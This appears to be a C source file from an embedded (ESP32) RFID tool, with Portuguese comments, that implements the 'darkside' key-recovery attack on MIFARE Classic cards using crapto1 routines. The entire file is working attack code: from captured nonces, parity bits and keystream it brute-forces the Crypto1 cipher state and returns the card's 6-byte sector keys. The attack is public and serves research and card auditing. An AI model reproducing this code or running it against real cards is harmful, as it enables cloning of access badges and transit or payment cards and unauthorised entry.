/*  darkside_recover.c
    Recuperacao de chave pelo ataque darkside (crapto1 / mfcuk, GPLv2+).
    Adaptado do exemplo do unigeek; candidatos de prefixo em array fixo.
*/
#include <string.h>
#include <stdlib.h>
#if defined(ESP32) || defined(ARDUINO_ARCH_ESP32)
#include <esp_heap_caps.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#define DARK_CEDE() vTaskDelay(1)
#else
#define DARK_CEDE() ((void)0)
#endif
#include "crapto1.h"

static const uint32_t fastfwd[2][8] = {
  { 0, 0x4BC53, 0xECB1, 0x450E2, 0x25E29, 0x6E27A, 0x2B298, 0x60ECB },
  { 0, 0x1D962, 0x4BC53, 0x56531, 0xECB1, 0x135D3, 0x450E2, 0x58980 }
};

#define MAX_PREFIXOS 1024

static int lfsr_prefix_ks(const uint8_t ks[8], int isodd, uint32_t *candidates, volatile uint8_t *cancela) {
  int size = 0;
  for (uint32_t i = 0; i < (1u << 21); ++i) {
    if (!(i & 0xFFF)) { if (cancela && *cancela) return -3; DARK_CEDE(); }
    int good = 1;
    for (uint32_t c = 0; good && c < 8; ++c) {
      uint32_t entry = i ^ fastfwd[isodd][c];
      good &= (BIT(ks[c], isodd) == filter(entry >> 1));
      good &= (BIT(ks[c], isodd + 2) == filter(entry));
    }
    if (good) {
      if (size >= MAX_PREFIXOS - 1) return -1;
      candidates[size++] = i;
    }
  }
  candidates[size] = (uint32_t)-1;
  return size;
}

static int check_one(uint32_t prefix, uint32_t rresp, const uint8_t parities[8][8],
                     uint32_t odd, uint32_t even, uint32_t uid_xor_nt,
                     uint8_t outKey[6]) {
  struct Crypto1State sl;
  int good = 1;
  for (uint32_t c = 0; good && c < 8; ++c) {
    sl.odd = odd ^ fastfwd[1][c];
    sl.even = even ^ fastfwd[0][c];
    lfsr_rollback_bit(&sl, 0, 0);
    lfsr_rollback_bit(&sl, 0, 0);
    uint32_t ks3 = lfsr_rollback_bit(&sl, 0, 0);
    uint32_t ks2 = lfsr_rollback_word(&sl, 0, 0);
    uint32_t ks1 = lfsr_rollback_word(&sl, prefix | c << 5, 1);
    uint32_t nr = ks1 ^ (prefix | c << 5);
    uint32_t rr = ks2 ^ rresp;
    good &= parity(nr & 0x000000ff) ^ parities[c][3] ^ BIT(ks2, 24);
    good &= parity(rr & 0xff000000) ^ parities[c][4] ^ BIT(ks2, 16);
    good &= parity(rr & 0x00ff0000) ^ parities[c][5] ^ BIT(ks2,  8);
    good &= parity(rr & 0x0000ff00) ^ parities[c][6] ^ BIT(ks2,  0);
    good &= parity(rr & 0x000000ff) ^ parities[c][7] ^ ks3;
  }
  if (!good) return 0;
  lfsr_rollback_word(&sl, uid_xor_nt, 0);
  uint64_t key = 0;
  crypto1_get_lfsr(&sl, &key);
  for (int i = 5; i >= 0; --i) {
    outKey[i] = (uint8_t)(key & 0xFF);
    key >>= 8;
  }
  return 1;
}

int darkside_recover_keys_cancel(uint32_t uid, uint32_t nt, uint64_t par_info,
                                 uint64_t ks_info, uint32_t nr, uint32_t ar,
                                 uint8_t *outKeys, int capacidade, volatile uint8_t *cancela) {
  uint32_t *odd, *even;
  uint8_t ks3x[8], par[8][8];
  uint32_t pos, i;
  int encontradas = 0, resultado;
  if (!outKeys || capacidade <= 0) return -2;
#if defined(ESP32) || defined(ARDUINO_ARCH_ESP32)
  odd = (uint32_t *)heap_caps_malloc(MAX_PREFIXOS * sizeof(uint32_t), MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  even = (uint32_t *)heap_caps_malloc(MAX_PREFIXOS * sizeof(uint32_t), MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
#else
  odd = (uint32_t *)malloc(MAX_PREFIXOS * sizeof(uint32_t));
  even = (uint32_t *)malloc(MAX_PREFIXOS * sizeof(uint32_t));
#endif
  if (!odd || !even) { free(odd); free(even); return -4; }
  nr &= 0xffffff1f;
  for (pos = 0; pos < 8; pos++) {
    ks3x[7 - pos] = (uint8_t)((ks_info >> (pos * 8)) & 0x0f);
    uint8_t bt = (uint8_t)((par_info >> (pos * 8)) & 0xff);
    for (i = 0; i < 8; i++) par[7 - pos][i] = (bt >> i) & 1;
  }
  int r = lfsr_prefix_ks(ks3x, 1, odd, cancela);
  if (r < 0) { resultado = r == -3 ? -3 : -1; goto fim; }
  r = lfsr_prefix_ks(ks3x, 0, even, cancela);
  if (r < 0) { resultado = r == -3 ? -3 : -1; goto fim; }
  for (uint32_t *o = odd; (int32_t)*o != -1; ++o) {
    if (cancela && *cancela) { resultado = -3; goto fim; }
    for (uint32_t *e = even; (int32_t)*e != -1; ++e) {
      if (cancela && *cancela) { resultado = -3; goto fim; }
      DARK_CEDE();
      uint32_t ov = *o, ev = *e;
      for (uint32_t top = 0; top < 64; ++top) {
        ov += 1u << 21;
        ev += (!(top & 7) + 1u) << 21;
        uint8_t candidata[6];
        if (check_one(nr, ar, par, ov, ev, uid ^ nt, candidata)) {
          if (encontradas >= capacidade) { resultado = -2; goto fim; }
          memcpy(outKeys + encontradas++ * 6, candidata, 6);
        }
      }
    }
  }
  resultado = encontradas;
fim:
  free(odd); free(even); return resultado;
}

int darkside_recover_keys(uint32_t uid, uint32_t nt, uint64_t par_info,
                          uint64_t ks_info, uint32_t nr, uint32_t ar,
                          uint8_t *outKeys, int capacidade) {
  return darkside_recover_keys_cancel(uid, nt, par_info, ks_info, nr, ar, outKeys, capacidade, 0);
}

int darkside_recover_key(uint32_t uid, uint32_t nt, uint64_t par_info,
                         uint64_t ks_info, uint32_t nr, uint32_t ar,
                         uint8_t outKey[6]) {
  int n = darkside_recover_keys(uid, nt, par_info, ks_info, nr, ar, outKey, 1);
  return n == -2 ? 1 : n;
}
